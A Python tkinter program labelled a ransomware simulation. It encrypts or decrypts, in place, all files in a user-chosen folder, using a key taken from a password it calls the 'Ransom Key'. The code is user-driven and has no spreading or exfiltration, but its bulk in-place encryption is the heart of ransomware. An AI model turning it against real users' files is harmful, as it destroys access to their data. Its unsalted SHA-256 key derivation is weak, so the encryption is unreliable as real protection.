import os
import tkinter as tk
from tkinter import ttk, messagebox, filedialog
from cryptography.fernet import Fernet
from base64 import urlsafe_b64encode
import hashlib

# Colors
BG_COLOR   = '#222b36'
FG_COLOR   = '#ffffff'
ACCENT     = '#0078d7'
BTN_NORMAL = '#0099ff'
BTN_HOVER  = '#00cfff'

TARGET_DIR = r"C:\Users\assas\Downloads\Telegram Desktop\py\test_files"

def generate_key(password: str):
    return urlsafe_b64encode(hashlib.sha256(password.encode()).digest())

def encrypt_files(directory, fernet, progress_bar, status_label):
    files = [f for f in os.listdir(directory) if os.path.isfile(os.path.join(directory, f))]
    for idx, filename in enumerate(files):
        filepath = os.path.join(directory, filename)
        status_label.config(text=f"Encrypting: {filename}", fg=ACCENT)
        status_label.update()
        with open(filepath, "rb") as file:
            data = file.read()
        encrypted = fernet.encrypt(data)
        with open(filepath, "wb") as file:
            file.write(encrypted)
        progress_bar['value'] = ((idx+1)/len(files))*100
        progress_bar.update()
    status_label.config(text="Encryption Complete!", fg="#36c47c")
    messagebox.showinfo("Done", "All files encrypted. Save your password securely!")

def decrypt_files(directory, fernet, progress_bar, status_label):
    files = [f for f in os.listdir(directory) if os.path.isfile(os.path.join(directory, f))]
    for idx, filename in enumerate(files):
        filepath = os.path.join(directory, filename)
        status_label.config(text=f"Decrypting: {filename}", fg=ACCENT)
        status_label.update()
        with open(filepath, "rb") as file:
            data = file.read()
        try:
            decrypted = fernet.decrypt(data)
            with open(filepath, "wb") as file:
                file.write(decrypted)
        except Exception as e:
            status_label.config(text=f"Failed: {filename}", fg="red")
            status_label.update()
        progress_bar['value'] = ((idx+1)/len(files))*100
        progress_bar.update()
    status_label.config(text="Decryption Complete!", fg="#36c47c")
    messagebox.showinfo("Done", "All files decrypted.")

def select_folder():
    folder_selected = filedialog.askdirectory()
    if folder_selected:
        entry_folder.delete(0, tk.END)
        entry_folder.insert(0, folder_selected)

def run_action():
    directory = entry_folder.get()
    if not os.path.isdir(directory):
        messagebox.showerror("Error", "Please select a valid directory.")
        return
    mode = var_mode.get()
    password = entry_password.get()
    if not password:
        messagebox.showerror("Error", "Password cannot be empty.")
        return

    key = generate_key(password)
    fernet = Fernet(key)
    progress_bar['value'] = 0

    if mode == "Encrypt":
        encrypt_files(directory, fernet, progress_bar, status_label)
    elif mode == "Decrypt":
        decrypt_files(directory, fernet, progress_bar, status_label)
    else:
        messagebox.showerror("Error", "Please select a valid mode (Encrypt or Decrypt).")

# --- GUI Setup ---
app = tk.Tk()
app.title("Ransomware Simulation GUI")
app.geometry("540x270")
app.resizable(False, False)
app.configure(bg=BG_COLOR)

# Styles for ttk widgets (progressbar)
style = ttk.Style(app)
style.theme_use('clam')
style.configure("blue.Horizontal.TProgressbar", foreground=ACCENT, background=ACCENT)

tk.Label(app, text="Target Folder:", bg=BG_COLOR, fg=FG_COLOR).pack(pady=(10,0))
frame_folder = tk.Frame(app, bg=BG_COLOR)
frame_folder.pack(fill="x", padx=20)
entry_folder = tk.Entry(frame_folder, bg="#fff", fg="#444")
entry_folder.pack(side="left", fill="x", expand=True)
entry_folder.insert(0, TARGET_DIR)
btn_browse = tk.Button(frame_folder, text="Browse...", command=select_folder, bg=BTN_NORMAL, fg=FG_COLOR, activebackground=BTN_HOVER)
btn_browse.pack(side="right", padx=5)

tk.Label(app, text="Mode:", bg=BG_COLOR, fg=FG_COLOR).pack(pady=(10,0))
var_mode = tk.StringVar(value="Encrypt")
frame_mode = tk.Frame(app, bg=BG_COLOR)
frame_mode.pack()
tk.Radiobutton(frame_mode, text="Encrypt", variable=var_mode, value="Encrypt", bg=BG_COLOR, fg=FG_COLOR, selectcolor=ACCENT).pack(side="left", padx=10)
tk.Radiobutton(frame_mode, text="Decrypt", variable=var_mode, value="Decrypt", bg=BG_COLOR, fg=FG_COLOR, selectcolor=ACCENT).pack(side="left", padx=10)

tk.Label(app, text="Password / Ransom Key:", bg=BG_COLOR, fg=FG_COLOR).pack(pady=(10,0))
entry_password = tk.Entry(app, show="*", bg="#fff", fg="#444")
entry_password.pack(fill="x", padx=20)

progress_bar = ttk.Progressbar(app, length=400, style="blue.Horizontal.TProgressbar", mode='determinate')
progress_bar.pack(pady=(15,0), padx=20)

status_label = tk.Label(app, text="", font=("Arial", 11), bg=BG_COLOR, fg=ACCENT)
status_label.pack()

def on_enter(e):
    btn_run.config(bg=BTN_HOVER)
def on_leave(e):
    btn_run.config(bg=BTN_NORMAL)

btn_run = tk.Button(app, text="🚀 Run", command=run_action, bg=BTN_NORMAL, fg=FG_COLOR, font=('Arial', 12, 'bold'), activebackground=BTN_HOVER)
btn_run.pack(pady=15)

btn_run.bind("<Enter>", on_enter)
btn_run.bind("<Leave>", on_leave)

app.mainloop()
